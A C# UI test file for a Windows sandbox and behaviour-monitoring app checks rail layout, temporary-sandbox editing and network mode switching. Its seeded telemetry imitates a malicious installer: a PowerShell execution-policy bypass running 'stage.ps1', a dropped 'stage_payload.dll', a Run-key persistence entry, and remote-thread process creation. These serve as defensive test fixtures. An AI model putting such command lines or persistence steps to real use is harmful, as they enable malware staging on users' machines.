            // 7b. Create Template modal (Name starts empty, placeholder shows "模板 3").
            viewModel.NavigateTemplatesCommand.Execute(null);
            viewModel.Library.ToggleCreateTemplatePanelCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(string.Empty, viewModel.Library.NewTemplateName);
            Assert.Equal("模板 3", viewModel.Library.NewTemplateNamePlaceholder);
            CaptureIfRequested(window, screenshotDir, "r3-create-template-placeholder-light.png");
            viewModel.Library.CloseCreateTemplatePanelCommand.Execute(null);
            PumpUi(window);

            // 7c. Import ISO modal (NewImageName starts empty; after inspect, placeholder shows "Windows 11" while input stays empty!).
            viewModel.NavigateBaseImagesCommand.Execute(null);
            viewModel.Library.ToggleImportIsoPanelCommand.Execute(null);
            viewModel.Library.IsoPath = @"C:\ISOs\Win11_24H2.iso";
            await viewModel.Library.InspectIsoCommand.ExecuteAsync(null);
            PumpUi(window);
            Assert.Equal(string.Empty, viewModel.Library.NewImageName);
            Assert.Equal("Windows 11", viewModel.Library.NewImageNamePlaceholder);
            CaptureIfRequested(window, screenshotDir, "r3-import-iso-placeholder-light.png");
            viewModel.Library.CloseImportIsoPanelCommand.Execute(null);
            PumpUi(window);

            // 7d. Sandboxes Snapshots tab dynamic placeholder ("快照 yyyy-MM-dd HH:mm").
            viewModel.NavigateSandboxesCommand.Execute(null);
            viewModel.Sandboxes.SelectTabSnapshotsCommand.Execute(null);
            PumpUi(window);
            Assert.Equal(string.Empty, viewModel.Sandboxes.NewSnapshotName);
            Assert.StartsWith("快照 ", viewModel.Sandboxes.SnapshotNamePlaceholder, StringComparison.Ordinal);

            // 7e. Onboarding Step 1 & Step 3 dynamic placeholders.
            await viewModel.Onboarding.InspectIsoAsync(@"C:\ISOs\Win11_24H2.iso");
            Assert.Equal(string.Empty, viewModel.Onboarding.ImageName);
            Assert.Equal("Windows 11", viewModel.Onboarding.DefaultImageNamePlaceholder);
            Assert.Equal("Windows 11", viewModel.Onboarding.EffectiveImageName);
            Assert.StartsWith("模板 ", viewModel.Onboarding.DefaultCustomTemplateNamePlaceholder, StringComparison.Ordinal);
        }
        finally
        {
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task Round4SandboxesTempLiveCollapsibleRailTrueTreeMultiFilterAndGraphPhysicsEndToEnd()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        const string TempRufusId = "eph-rufus-live";
        const string TempLongName = "rufus-4.13p-portable-signed-installer-x64.exe";
        const string TempAirGappedId = "eph-offline-sample";

        DateTimeOffset now = DateTimeOffset.UtcNow;
        SandvisorStateDocument baseSeed = CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode);

        // Configure persistent sandboxes so ALL left-rail badges & network icons
        // (Hourglass, Moon, Sliders, Ban, Globe, Network) render simultaneously!
        SandboxProfile reviewHibernated = baseSeed.Sandboxes[0] with
        {
            SavedStateFilePath = @"C:\ProgramData\Sandvisor\sandboxes\sbx-review-lab\state.vmrs",
            Network = new NetworkProfileConfig(NetworkIsolationMode.StandardNat),
        };
        SandboxProfile triageAirGapped = baseSeed.Sandboxes[1] with
        {
            Network = new NetworkProfileConfig(NetworkIsolationMode.AirGapped),
        };
        SandboxProfile devTransparent = baseSeed.Sandboxes[2] with
        {
            SavedStateFilePath = null,
            Network = new NetworkProfileConfig(NetworkIsolationMode.Transparent),
        };

        SandvisorStateDocument seedState = baseSeed with
        {
            Sandboxes = [reviewHibernated, triageAirGapped, devTransparent],
        };

        // Running sandboxes: persistent AirGapped + temporary AirGapped + temporary InternetOnly (Plan 9 enabled).
        // SandboxesViewModel inserts temporary items at index 0 in order, placing tempRufus cleanly at the top!
        List<RunningSandboxInfo> seedRunning =
        [
            new RunningSandboxInfo(
                SandboxId: TriageSandboxId,
                ComputeSystemId: "vm-r4-triage",
                Name: triageAirGapped.Name,
                LifecycleMode: LifecycleMode.Ephemeral,
                State: SandboxInstanceState.Running,
                ActiveWindowCount: 1,
                ActiveProcessCount: 1,
                LocalRdpTunnelPort: 54101,
                BorderAccentHex: "#0F766E",
                GuestUsername: SandvisorConstants.DefaultGuestUsername,
                ProtectedPasswordBase64: null,
                StartedAtUtc: now.AddMinutes(-5),
                NetworkMode: NetworkIsolationMode.AirGapped,
                TemplateId: CleanTemplateId,
                CanSaveState: false,
                HasPlan9Device: false,
                IsTelemetryEnabled: true,
                EffectiveNetwork: new NetworkProfileConfig(NetworkIsolationMode.AirGapped)),
            new RunningSandboxInfo(
                SandboxId: TempAirGappedId,
                ComputeSystemId: "vm-r4-temp-offline",
                Name: "offline-sample-checker.exe",
                LifecycleMode: LifecycleMode.Ephemeral,
                State: SandboxInstanceState.Running,
                ActiveWindowCount: 1,
                ActiveProcessCount: 1,
                LocalRdpTunnelPort: 54102,
                BorderAccentHex: "#D97706",
                GuestUsername: SandvisorConstants.DefaultGuestUsername,
                ProtectedPasswordBase64: null,
                StartedAtUtc: now.AddMinutes(-4),
                NetworkMode: NetworkIsolationMode.AirGapped,
                TemplateId: CleanTemplateId,
                CanSaveState: false,
                HasPlan9Device: false,
                IsTelemetryEnabled: true,
                EffectiveNetwork: new NetworkProfileConfig(NetworkIsolationMode.AirGapped)),
            new RunningSandboxInfo(
                SandboxId: TempRufusId,
                ComputeSystemId: "vm-r4-temp-rufus",
                Name: TempLongName,
                LifecycleMode: LifecycleMode.Ephemeral,
                State: SandboxInstanceState.Running,
                ActiveWindowCount: 2,
                ActiveProcessCount: 4,
                LocalRdpTunnelPort: 54103,
                BorderAccentHex: "#0066CC",
                GuestUsername: SandvisorConstants.DefaultGuestUsername,
                ProtectedPasswordBase64: null,
                StartedAtUtc: now.AddMinutes(-3),
                NetworkMode: NetworkIsolationMode.InternetOnly,
                TemplateId: CleanTemplateId,
                CanSaveState: false,
                HasPlan9Device: true,
                IsTelemetryEnabled: true,
                EffectiveNetwork: new NetworkProfileConfig(NetworkIsolationMode.InternetOnly),
                ActiveSharedFolders: []),
        ];

        // Extract REAL Windows icons so Process Tree renders authentic decoded app icons.
        string explorerPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "explorer.exe");
        string cmdPath = Path.Combine(Environment.SystemDirectory, "cmd.exe");
        string notepadPath = Path.Combine(Environment.SystemDirectory, "notepad.exe");
        string? explorerIcon = ProcessIconExtractor.TryExtractIconPngBase64(explorerPath);
        string? cmdIcon = ProcessIconExtractor.TryExtractIconPngBase64(cmdPath);
        string? notepadIcon = ProcessIconExtractor.TryExtractIconPngBase64(notepadPath);
        Assert.False(string.IsNullOrWhiteSpace(explorerIcon));
        Assert.False(string.IsNullOrWhiteSpace(cmdIcon));
        Assert.False(string.IsNullOrWhiteSpace(notepadIcon));

        Dictionary<string, string> iconMap = new(StringComparer.OrdinalIgnoreCase)
        {
            [$@"C:\Users\admin\Downloads\{TempLongName}"] = explorerIcon!,
            [@"C:\Windows\System32\cmd.exe"] = cmdIcon!,
            [@"C:\Windows\System32\notepad.exe"] = notepadIcon!,
        };

        // Build rich 4-level hierarchical telemetry with RemoteThread & WMI provenance + filterable Files/Registry/Network/Artifacts.
        var r4Snapshot = new SandboxTelemetrySnapshot(
            SandboxId: TempRufusId,
            SandboxName: TempLongName,
            IsRunning: true,
            CanOfflineScan: false,
            HasOfflineScan: false,
            LastOfflineScanUtc: null,
            Processes:
            [
                new TelemetryProcessRecord(
                    ProcessId: 1100,
                    ParentProcessId: 400,
                    ImageName: TempLongName,
                    ImagePath: $@"C:\Users\admin\Downloads\{TempLongName}",
                    CommandLine: $"\"C:\\Users\\admin\\Downloads\\{TempLongName}\"",
                    StartedAtUtc: now.AddMinutes(-3),
                    IsAlive: true,
                    IsTrackedRoot: true,
                    ProcessStartKey: 10001UL,
                    ParentProcessStartKey: 0UL),
                new TelemetryProcessRecord(
                    ProcessId: 2100,
                    ParentProcessId: 1100,
                    ImageName: "cmd.exe",
                    ImagePath: @"C:\Windows\System32\cmd.exe",
                    CommandLine: "cmd.exe /c powershell -NoProfile -File stage.ps1",
                    StartedAtUtc: now.AddMinutes(-2).AddSeconds(-40),
                    IsAlive: true,
                    ProcessStartKey: 10002UL,
                    ParentProcessStartKey: 10001UL),
                new TelemetryProcessRecord(
                    ProcessId: 3100,
                    ParentProcessId: 2100,
                    ImageName: "powershell.exe",
                    ImagePath: @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    CommandLine: "powershell.exe -NoProfile -ExecutionPolicy Bypass -File stage.ps1",
                    StartedAtUtc: now.AddMinutes(-2).AddSeconds(-20),
                    IsAlive: true,
                    ProcessStartKey: 10003UL,
                    ParentProcessStartKey: 10002UL),
                new TelemetryProcessRecord(
                    ProcessId: 4100,
                    ParentProcessId: 3100,
                    ImageName: "notepad.exe",
                    ImagePath: @"C:\Windows\System32\notepad.exe",
                    CommandLine: @"C:\Windows\System32\notepad.exe",
                    StartedAtUtc: now.AddMinutes(-2),
                    IsAlive: true,
                    ProcessStartKey: 10004UL,
                    ParentProcessStartKey: 10003UL,
                    CreatorProcessId: 3100,
                    CreationMethod: "RemoteThread"),
                new TelemetryProcessRecord(
                    ProcessId: 4200,
                    ParentProcessId: 3100,
                    ImageName: "wmiprvse-child.exe",
                    ImagePath: @"C:\Tools\wmiprvse-child.exe",
                    CommandLine: "wmiprvse-child.exe --probe",
                    StartedAtUtc: now.AddMinutes(-1).AddSeconds(-50),
                    ExitedAtUtc: now.AddMinutes(-1).AddSeconds(-10),
                    ExitCode: 0,
                    IsAlive: false,
                    ProcessStartKey: 10005UL,
                    ParentProcessStartKey: 10003UL,
                    CreatorProcessId: 3100,
                    CreationMethod: "Wmi"),
                new TelemetryProcessRecord(
                    ProcessId: 2200,
                    ParentProcessId: 1100,
                    ImageName: "certutil.exe",
                    ImagePath: @"C:\Windows\System32\certutil.exe",
                    CommandLine: "certutil.exe -hashfile stage_payload.dll SHA256",
                    StartedAtUtc: now.AddMinutes(-1).AddSeconds(-30),
                    ExitedAtUtc: now.AddMinutes(-1),
                    ExitCode: 0,
                    IsAlive: false,
                    ProcessStartKey: 10006UL,
                    ParentProcessStartKey: 10001UL),
            ],
            Files:
            [
                new TelemetryFileEvent(
                    Sequence: 1,
                    TimestampUtc: now.AddSeconds(-60),
                    Action: "Created",
                    Path: @"C:\Users\admin\AppData\Roaming\RufusCache\stage_payload.dll",
                    ProcessName: "powershell.exe",
                    ProcessId: 3100,
                    SizeBytes: 184320,
                    Sha256: "4e07408562bedb8b60ce05c1decfe3ad16b72230967de01f640b7e4729b49fce",
                    CanExtract: true),
                new TelemetryFileEvent(
                    Sequence: 2,
                    TimestampUtc: now.AddSeconds(-55),
                    Action: "Created",
                    Path: @"C:\Users\admin\AppData\Local\Temp\drop_config.json",
                    ProcessName: "cmd.exe",
                    ProcessId: 2100,
                    SizeBytes: 4096,
                    Sha256: "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
                    CanExtract: true),
                new TelemetryFileEvent(
                    Sequence: 3,
                    TimestampUtc: now.AddSeconds(-50),
                    Action: "Created",
                    Path: @"C:\ProgramData\PublicLogs\install.log",
                    ProcessName: TempLongName,
                    ProcessId: 1100,
                    SizeBytes: 2048,
                    Sha256: "b1d5781111d84f7b3fe45a0852e59758cd7a87e5a07f8d38e8305b4d3e3f9a10",
                    CanExtract: true),
                new TelemetryFileEvent(
                    Sequence: 4,
                    TimestampUtc: now.AddSeconds(-45),
                    Action: "Modified",
                    Path: @"C:\Users\admin\AppData\Local\Temp\cache_index.db",
                    ProcessName: "notepad.exe",
                    ProcessId: 4100,
                    SizeBytes: 16384,
                    Sha256: null,
                    CanExtract: false),
                new TelemetryFileEvent(
                    Sequence: 5,
                    TimestampUtc: now.AddSeconds(-40),
                    Action: "Deleted",
                    Path: @"C:\Users\admin\Desktop\temp_unpack.tmp",
                    ProcessName: "cmd.exe",
                    ProcessId: 2100,
                    SizeBytes: 0,
                    Sha256: null,
                    CanExtract: false),
                new TelemetryFileEvent(
                    Sequence: 6,
                    TimestampUtc: now.AddSeconds(-35),
                    Action: "Renamed",
                    Path: @"C:\Users\admin\Documents\readme_copy.txt",
                    ProcessName: "notepad.exe",
                    ProcessId: 4100,
                    SizeBytes: 1024,
                    Sha256: null,
                    CanExtract: false),
            ],
            Registry:
            [
                new TelemetryRegistryEvent(
                    Sequence: 10,
                    TimestampUtc: now.AddSeconds(-30),
                    Action: "SetValue",
                    KeyPath: @"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    ValueName: "RufusHelper",
                    ValueData: @"C:\Users\admin\AppData\Roaming\RufusCache\stage_payload.dll",
                    ProcessName: "powershell.exe",
                    ProcessId: 3100,
                    IsPersistence: true),
                new TelemetryRegistryEvent(
                    Sequence: 11,
                    TimestampUtc: now.AddSeconds(-25),
                    Action: "CreateKey",
                    KeyPath: @"HKCU\Software\RufusPortable\State",
                    ValueName: null,
                    ValueData: null,
                    ProcessName: TempLongName,
                    ProcessId: 1100,
                    IsPersistence: false),
            ],
            Network:
            [
                new TelemetryNetworkEvent(
                    Sequence: 20,
                    TimestampUtc: now.AddSeconds(-20),
                    Protocol: "DNS",
                    RemoteEndpoint: "1.1.1.1",
                    DomainName: "rufus.ie",
                    RemotePort: 53,
                    ProcessName: TempLongName,
                    ProcessId: 1100,
                    IsBlocked: false,
                    BytesSent: 92),
                new TelemetryNetworkEvent(
                    Sequence: 21,
                    TimestampUtc: now.AddSeconds(-15),
                    Protocol: "TCP",
                    RemoteEndpoint: "192.168.1.50",
                    DomainName: "nas.local",
                    RemotePort: 445,
                    ProcessName: "notepad.exe",
                    ProcessId: 4100,
                    IsBlocked: true,
                    BytesSent: 0),
                new TelemetryNetworkEvent(
                    Sequence: 22,
                    TimestampUtc: now.AddSeconds(-10),
                    Protocol: "TCP",
                    RemoteEndpoint: "104.21.44.8",
                    DomainName: "cdn.rufus.ie",
                    RemotePort: 443,
                    ProcessName: "powershell.exe",
                    ProcessId: 3100,
                    IsBlocked: false,
                    BytesSent: 14336),
            ],
            LastSequence: 22,
            ProcessIconsBase64: iconMap);

        var backend = new RecordingBackendClient(seedState, seedRunning)
        {
            HostVpnAdapters =
            [
                new HostVpnAdapterInfo(
                    Id: "{11111111-1111-1111-1111-111111111111}",
                    Name: "wg0",
                    Description: "WireGuard Tunnel",
                    IsUp: true,
                    IsLikelyVpn: true,
                    HasDefaultRoute: true,
                    Ipv4Address: "10.66.0.2"),
                new HostVpnAdapterInfo(
                    Id: "{22222222-2222-2222-2222-222222222222}",
                    Name: "Meta",
                    Description: "Clash Meta TUN",
                    IsUp: false,
                    IsLikelyVpn: true,
                    HasDefaultRoute: false),
            ],
        };
        backend.SetTelemetry(TempRufusId, r4Snapshot);

        using var rail = new RecordingRailSessionController();
        using var viewModel = new MainViewModel(backend, rail);
        viewModel.Inspector.SearchDebounceDelay = TimeSpan.Zero;
        var window = new MainWindow(viewModel, ownsViewModel: false, enableBackgroundPolling: false);
        window.Show();
        try
        {
            await viewModel.RefreshStateAsync();
            PumpUi(window);

            // =========================================================================
            // 1. SandboxesView Collapsible Left Rail & Temporary Auto-Clean Live Edits
            // =========================================================================
            viewModel.NavigateSandboxesCommand.Execute(null);
            viewModel.Sandboxes.SelectSandboxById(TempRufusId);
            PumpUi(window);

            SandboxesView sandboxesView = FindSingleDescendant<SandboxesView>(window);

            // Both MainWindow nav rail and SandboxesView left rail carry CollapsibleRail class.
            Border mainNavRail = window
                .GetVisualDescendants()
                .OfType<Border>()
                .First(b => b.Classes.Contains("CollapsibleRail") && !b.Classes.Contains("SandboxListRail"));
            Assert.Contains("CollapsibleRail", mainNavRail.Classes);

            Border? sandboxListRail = sandboxesView.FindControl<Border>("SandboxListRail");
            Assert.NotNull(sandboxListRail);
            Assert.Contains("CollapsibleRail", sandboxListRail.Classes);

            // All 6 left-rail icons (Hourglass, Moon, Sliders, Ban, Globe, Network) render visibly with ZERO "—" chains!
            List<IconKind> visibleRailIcons = sandboxListRail
                .GetVisualDescendants()
                .OfType<SvgIcon>()
                .Where(icon => icon.IsEffectivelyVisible)
                .Select(icon => icon.Kind)
                .ToList();
            foreach (IconKind expectedIcon in new[]
            {
                IconKind.Hourglass,
                IconKind.Moon,
                IconKind.Sliders,
                IconKind.Ban,
                IconKind.Globe,
                IconKind.Network,
            })
            {
                Assert.Contains(expectedIcon, visibleRailIcons);
            }

            List<TextBlock> visibleRailTexts = sandboxListRail
                .GetVisualDescendants()
                .OfType<TextBlock>()
                .Where(tb => tb.IsEffectivelyVisible && !string.IsNullOrWhiteSpace(tb.Text))
                .ToList();
            Assert.Contains(visibleRailTexts, tb => string.Equals(tb.Text, TempLongName, StringComparison.Ordinal));
            Assert.DoesNotContain(visibleRailTexts, tb => tb.Text!.Contains('—'));

            // Resizing SandboxListWidth clamps cleanly to 185..400, and ToggleSandboxList collapses to 52 and expands back.
            Assert.NotNull(sandboxesView.FindControl<Thumb>("SandboxListResizeThumb"));
            Assert.Equal(SandboxesViewModel.DefaultSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);
            viewModel.Sandboxes.ResizeSandboxList(-500);
            Assert.Equal(SandboxesViewModel.MinSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);
            viewModel.Sandboxes.ResizeSandboxList(800);
            Assert.Equal(SandboxesViewModel.MaxSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);
            viewModel.Sandboxes.ResetSandboxListWidth();
            Assert.Equal(SandboxesViewModel.DefaultSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);

            viewModel.Sandboxes.ToggleSandboxListCommand.Execute(null);
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.IsSandboxListCollapsed);
            Assert.Equal(SandboxesViewModel.CollapsedSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-sandboxes-collapsed-light.png");

            viewModel.Sandboxes.ToggleSandboxListCommand.Execute(null);
            PumpUi(window);
            Assert.False(viewModel.Sandboxes.IsSandboxListCollapsed);
            Assert.Equal(SandboxesViewModel.DefaultSandboxListWidth, viewModel.Sandboxes.SandboxListWidth);

            // Temporary Auto-Clean Sandbox: clean status text ("运行中", no "自动清理" clutter).
            Assert.True(viewModel.Sandboxes.IsSelectedSandboxTemporary);
            Assert.Equal("运行中", viewModel.Sandboxes.SelectedStatusText);
            Assert.DoesNotContain("自动清理", viewModel.Sandboxes.SelectedStatusText, StringComparison.Ordinal);

            // General tab: Template/Lifecycle/PinOnHome disabled; Header inline title, BorderAccent & BehaviorMonitoring live-editable!
            viewModel.Sandboxes.SelectTabGeneralCommand.Execute(null);
            PumpUi(window);
            Assert.False(viewModel.Sandboxes.CanEditPersistentOnlyFields);
            Assert.False(viewModel.Sandboxes.CanEditSelectedTemplate);
            Assert.True(viewModel.Sandboxes.CanRenameSelected);

            InlineEditableTitle? headerTitle = sandboxesView.FindControl<InlineEditableTitle>("SelectedSandboxHeaderTitle");
            ComboBox? templateCombo = sandboxesView.FindControl<ComboBox>("SandboxTemplateComboBox");
            ToggleButton? monitoringToggle = sandboxesView.FindControl<ToggleButton>("SandboxBehaviorMonitoringToggle");
            ToggleButton? apiHookingToggle = sandboxesView.FindControl<ToggleButton>("SandboxApiHookingToggle");
            Assert.NotNull(headerTitle);
            Assert.NotNull(templateCombo);
            Assert.NotNull(monitoringToggle);
            Assert.NotNull(apiHookingToggle);
            Assert.True(headerTitle.IsEditable);
            Assert.False(templateCombo.IsEnabled);
            Assert.True(monitoringToggle.IsEnabled);
            Assert.True(apiHookingToggle.IsEnabled);
            Assert.DoesNotContain(
                sandboxesView.GetVisualDescendants().OfType<TextBox>(),
                static tb => tb.IsEffectivelyVisible && tb.Classes.Contains("Field"));

            List<Button> visibleLifecycleButtons = sandboxesView
                .GetVisualDescendants()
                .OfType<Button>()
                .Where(b => b.IsEffectivelyVisible && b.Classes.Contains("SegBtn"))
                .ToList();
            Assert.NotEmpty(visibleLifecycleButtons);
            Assert.All(visibleLifecycleButtons, b => Assert.False(b.IsEnabled));

            ToggleButton pinOnHomeToggle = sandboxesView
                .GetVisualDescendants()
                .OfType<ToggleButton>()
                .Single(tb => tb.IsEffectivelyVisible
                    && tb.Classes.Contains("FlatToggle")
                    && !ReferenceEquals(tb, monitoringToggle)
                    && !ReferenceEquals(tb, apiHookingToggle));
            Assert.False(pinOnHomeToggle.IsEnabled);

            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-sandboxes-temp-general-light.png");
            viewModel.Settings.SetThemeDarkCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);
            viewModel.Notifications.Clear();
            CaptureIfRequested(window, screenshotDir, "r4-sandboxes-temp-general-dark.png");
            viewModel.Settings.SetThemeLightCommand.Execute(null);
            await viewModel.Settings.WaitForPendingSaveAsync();
            PumpUi(window);

            int persistedCountBefore = backend.PersistedSandboxes.Count;
            viewModel.Sandboxes.SelectBorderSwatchCommand.Execute("#0F766E");
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            viewModel.Sandboxes.EditEnableBehaviorMonitoring = false;
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);

            Assert.Equal(persistedCountBefore, backend.PersistedSandboxes.Count);
            Assert.DoesNotContain(backend.PersistedSandboxes, s => string.Equals(s.Id, TempRufusId, StringComparison.OrdinalIgnoreCase));
            RunningSandboxInfo liveTempAfterGeneral = Assert.Single(backend.RunningSandboxes, r => r.SandboxId == TempRufusId);
            Assert.Equal("#0F766E", liveTempAfterGeneral.BorderAccentHex);
            Assert.False(liveTempAfterGeneral.IsTelemetryEnabled);
            Assert.Contains(backend.SentRequests, r => r.Command == IpcCommands.SaveSandbox && r.Profile?.Id == TempRufusId);
            Assert.Contains(rail.BorderColorUpdates, u => u.SandboxId == TempRufusId && u.AccentHex == "#0F766E");

            // Re-enable monitoring live so Inspector shows active live telemetry below.
            viewModel.Sandboxes.EditEnableBehaviorMonitoring = true;
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.True(backend.RunningSandboxes.Single(r => r.SandboxId == TempRufusId).IsTelemetryEnabled);

            static Button FindNetworkModeCard(SandboxesView view, string modeParameter)
            {
                return Assert.Single(
                    view.GetVisualDescendants().OfType<Button>(),
                    b => b.IsEffectivelyVisible
                        && b.Classes.Contains("ChoiceCard")
                        && string.Equals(b.CommandParameter as string, modeParameter, StringComparison.Ordinal));
            }

            static void AssertTopLevelHintWithoutInlineBanner(SandboxesView view)
            {
                Assert.Single(
                    view.GetVisualDescendants().OfType<TextBlock>(),
                    tb => tb.IsEffectivelyVisible
                        && string.Equals(tb.Text, Loc.Instance.SandboxesTemporaryReadOnlyHint, StringComparison.Ordinal));
                Assert.DoesNotContain(
                    view.GetVisualDescendants().OfType<Border>(),
                    b => b.IsEffectivelyVisible && b.Classes.Contains("SubtleNoticeBanner"));
            }

            // Network tab on InternetOnly temp sandbox: InternetOnly <-> StandardNat live; AirGapped/Transparent/VpnTunnel/Ports disabled; no duplicate inline banner!
            viewModel.Sandboxes.SelectTabNetworkCommand.Execute(null);
            await viewModel.Sandboxes.RefreshHostVpnAdaptersAsync(TestContext.Current.CancellationToken);
            PumpUi(window);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.True(viewModel.Sandboxes.CanEditTemporaryNetworkLive);
            Assert.Equal(1.0, viewModel.Sandboxes.NetworkTabOpacity);
            Assert.True(viewModel.Sandboxes.NetworkEditor.CanSelectInternetOnly);
            Assert.True(viewModel.Sandboxes.NetworkEditor.CanSelectStandardNat);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectAirGapped);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectTransparent);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectVpnTunnel);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanEditPortForwarding);
            Assert.True(FindNetworkModeCard(sandboxesView, "InternetOnly").IsEnabled);
            Assert.True(FindNetworkModeCard(sandboxesView, "StandardNat").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "AirGapped").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "Transparent").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "VpnTunnel").IsEnabled);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("AirGapped");
            Assert.Equal(NetworkIsolationMode.InternetOnly, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("Transparent");
            Assert.Equal(NetworkIsolationMode.InternetOnly, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("VpnTunnel");
            Assert.Equal(NetworkIsolationMode.InternetOnly, viewModel.Sandboxes.NetworkEditor.SelectedMode);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("StandardNat");
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.Equal(NetworkIsolationMode.StandardNat, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            Assert.Equal(NetworkIsolationMode.StandardNat, backend.RunningSandboxes.Single(r => r.SandboxId == TempRufusId).NetworkMode);
            Assert.DoesNotContain(backend.PersistedSandboxes, s => s.Id == TempRufusId);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("InternetOnly");
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.Equal(NetworkIsolationMode.InternetOnly, viewModel.Sandboxes.NetworkEditor.SelectedMode);

            // AirGapped / VpnTunnel temp sandbox: live AirGapped <-> VpnTunnel + live VPN adapter switching, no inline banner!
            viewModel.Sandboxes.SelectSandboxById(TempAirGappedId);
            PumpUi(window);
            Assert.True(viewModel.Sandboxes.IsSelectedSandboxTemporary);
            Assert.True(viewModel.Sandboxes.CanEditTemporaryNetworkLive);
            Assert.Equal(1.0, viewModel.Sandboxes.NetworkTabOpacity);
            AssertTopLevelHintWithoutInlineBanner(sandboxesView);
            Assert.True(viewModel.Sandboxes.NetworkEditor.CanSelectAirGapped);
            Assert.True(viewModel.Sandboxes.NetworkEditor.CanSelectVpnTunnel);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectInternetOnly);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectStandardNat);
            Assert.False(viewModel.Sandboxes.NetworkEditor.CanSelectTransparent);
            Assert.True(FindNetworkModeCard(sandboxesView, "AirGapped").IsEnabled);
            Assert.True(FindNetworkModeCard(sandboxesView, "VpnTunnel").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "InternetOnly").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "StandardNat").IsEnabled);
            Assert.False(FindNetworkModeCard(sandboxesView, "Transparent").IsEnabled);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("InternetOnly");
            Assert.Equal(NetworkIsolationMode.AirGapped, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("StandardNat");
            Assert.Equal(NetworkIsolationMode.AirGapped, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("Transparent");
            Assert.Equal(NetworkIsolationMode.AirGapped, viewModel.Sandboxes.NetworkEditor.SelectedMode);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("VpnTunnel");
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.Equal(NetworkIsolationMode.VpnTunnel, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            RunningSandboxInfo liveTempVpn = Assert.Single(backend.RunningSandboxes, r => r.SandboxId == TempAirGappedId);
            Assert.Equal(NetworkIsolationMode.VpnTunnel, liveTempVpn.NetworkMode);
            Assert.Equal("{11111111-1111-1111-1111-111111111111}", liveTempVpn.EffectiveNetwork?.VpnAdapterId);
            Assert.Equal("wg0", liveTempVpn.EffectiveNetwork?.VpnAdapterName);
            Assert.DoesNotContain(backend.PersistedSandboxes, s => s.Id == TempAirGappedId);

            VpnAdapterOptionItem tempMetaAdapter = Assert.Single(viewModel.Sandboxes.NetworkEditor.HostVpnAdapters, a => a.Name == "Meta");
            viewModel.Sandboxes.NetworkEditor.SelectedVpnAdapter = tempMetaAdapter;
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            RunningSandboxInfo liveTempVpnSwitched = Assert.Single(backend.RunningSandboxes, r => r.SandboxId == TempAirGappedId);
            Assert.Equal(NetworkIsolationMode.VpnTunnel, liveTempVpnSwitched.NetworkMode);
            Assert.Equal("{22222222-2222-2222-2222-222222222222}", liveTempVpnSwitched.EffectiveNetwork?.VpnAdapterId);
            Assert.Equal("Meta", liveTempVpnSwitched.EffectiveNetwork?.VpnAdapterName);
            Assert.DoesNotContain(backend.PersistedSandboxes, s => s.Id == TempAirGappedId);

            viewModel.Sandboxes.NetworkEditor.SelectModeCommand.Execute("AirGapped");
            await viewModel.Sandboxes.WaitForPendingSaveAsync();
            PumpUi(window);
            Assert.Equal(NetworkIsolationMode.AirGapped, viewModel.Sandboxes.NetworkEditor.SelectedMode);
            Assert.Equal(NetworkIsolationMode.AirGapped, backend.RunningSandboxes.Single(r => r.SandboxId == TempAirGappedId).NetworkMode);

            // Folders & Devices tab on temp sandboxes: no duplicate inline banner; Plan 9 disabled temp sandbox stays dimmed.
